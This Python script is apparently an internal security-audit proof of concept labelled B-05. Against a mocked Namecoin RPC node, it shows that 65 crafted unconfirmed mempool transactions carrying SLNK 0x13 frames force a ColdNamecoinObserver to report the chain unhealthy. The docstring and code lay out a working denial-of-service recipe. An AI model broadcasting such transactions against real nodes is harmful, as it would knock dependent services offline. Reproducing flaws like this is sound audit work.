#!/usr/bin/env python3
"""PoC B-05 (BLOCKER): Global Unauthenticated Mempool DoS Kill-Switch in ColdNamecoinObserver Step 4b
(0x13 Cold Discovery).

Step 4b iterates over ALL live mempool transactions in `collected_txs` without checking whether
they are confirmed or belong to any tracked name lineage. Broadcasting 65 tiny unconfirmed
non-name P2WPKH self-spends carrying 82B `SLNK 0x13` frames referencing 65 existing historical
OP_NAME_FIRSTUPDATE outpoints forces `rebind_budget_exhausted = True -> node_reachable = False`
(`CHAIN_UNHEALTHY`) on EVERY `build_chain_view()` call network-wide!

Refs:
  - tools/nc_rpc_adapter.py:1790, 1971-2037, 2152-2159

Exit 0 iff reproduced (with positive and negative controls).
"""
from __future__ import annotations

import sys
from pathlib import Path

REPO_ROOT = Path(__file__).resolve().parents[2]
sys.path.insert(0, str(REPO_ROOT / "tools"))

import build_refusal_matrix as rm
import nc_rpc_adapter as nca
import seallink_ref as sl


def _build_mock_node(num_spam: int):
    gen = "0f9188f13cb7b2c71f2a335e3a4fc328bf5beb436012afca590b1a11466e2206"
    bh = {0: gen, 10: rm._h32("b05-bh10"), 20: rm._h32("b05-bh20")}
    k = rm._kp("b05-k")
    spk_b = sl.compile_script_policy({"kind": "key", "pk": k["comp"]})[0]

    raw_txs: dict[str, dict] = {}
    name_hist: dict[str, list] = {}
    mempool_ids: list[str] = []

    for i in range(num_spam):
        nm = f"id/hist-name-{i:03d}"
        fu_tx = rm._h32(f"b05-fu-{i}")
        fu_spk = sl.encode_name_output("NAME_FIRSTUPDATE", spk_b, name=nm.encode(), rand=b"\x01" * 20, value=b"{}").hex()
        raw_txs[fu_tx] = {
            "txid": fu_tx,
            "blockhash": bh[10],
            "vin": [],
            "vout": [{"n": 0, "value_sat": 1000, "scriptPubKey": {"hex": fu_spk}}],
        }
        name_hist[nm] = [{"name": nm, "txid": fu_tx, "vout": 0, "height": 10}]

        # Unprivileged mempool non-name tx carrying 82B SLNK 0x13 pointing to fu_tx:0
        spam_tx = rm._h32(f"b05-spam-{i}")
        op13 = sl.encode_opreturn(0x13, rm._h32(f"b05-cid-{i}"), b2_reg_txid_hex=fu_tx, b2_reg_vout=0, delay_blocks=144).hex()
        raw_txs[spam_tx] = {
            "txid": spam_tx,
            "vin": [],
            "vout": [{"n": 0, "value_sat": 0, "scriptPubKey": {"hex": op13}}],
        }
        mempool_ids.append(spam_tx)

    def rpc(method: str, *args):
        if method == "getblockchaininfo":
            return {"chain": "regtest", "blocks": 20, "headers": 20, "bestblockhash": bh[20], "initialblockdownload": False, "mediantime": 1700001000}
        if method == "getindexinfo":
            return {"txindex": {"synced": True, "best_block_height": 20}}
        if method == "getblockhash":
            return bh[int(args[0])]
        if method == "getblockheader":
            h = next(k_h for k_h, v_h in bh.items() if v_h == args[0])
            return {"hash": args[0], "height": h, "confirmations": 21 - h, "time": 1700000000 + h * 60, "mediantime": 1700000000 + h * 60}
        if method == "getrawmempool":
            return list(mempool_ids)
        if method == "getrawtransaction":
            if args[0] in raw_txs:
                return raw_txs[args[0]]
            raise RuntimeError("error code: -5")
        if method == "name_history":
            return name_hist.get(args[0], [])
        if method == "gettxout":
            return None
        return {}

    return rpc


def main() -> int:
    # Negative control: Clean mempool (0 spam txs) -> node_reachable == True
    rpc_clean = _build_mock_node(0)
    obs_clean = nca.ColdNamecoinObserver(
        rpc_clean, [("peer-1", rpc_clean)],
        network="regtest", clock_mode="regtest_deterministic",
        allow_local_clock_for_testing=True,
    )
    cv_clean = obs_clean.build_chain_view()
    assert cv_clean["node_reachable"] is True, cv_clean
    print(f"[NEG] Clean mempool (0 spam txs): node_reachable={cv_clean['node_reachable']}, names={len(cv_clean['names'])}")

    # Positive control: 65 unauthenticated mempool 0x13 txs -> build_chain_view() with ZERO target names fails closed!
    rpc_spam = _build_mock_node(65)
    obs_spam = nca.ColdNamecoinObserver(
        rpc_spam, [("peer-1", rpc_spam)],
        network="regtest", clock_mode="regtest_deterministic",
        allow_local_clock_for_testing=True,
    )
    cv_spam = obs_spam.build_chain_view()
    assert cv_spam["node_reachable"] is False, f"[POS] Expected node_reachable=False, got {cv_spam['node_reachable']}"
    assert len(cv_spam["names"]) == 64, f"Expected 64 unrelated names forced into view, got {len(cv_spam['names'])}"
    print(f"[POS] 65 unconfirmed mempool 0x13 spam txs: node_reachable={cv_spam['node_reachable']} (CHAIN_UNHEALTHY!), forced_names={len(cv_spam['names'])}")

    print("PASS: B-05 reproduced cleanly.")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
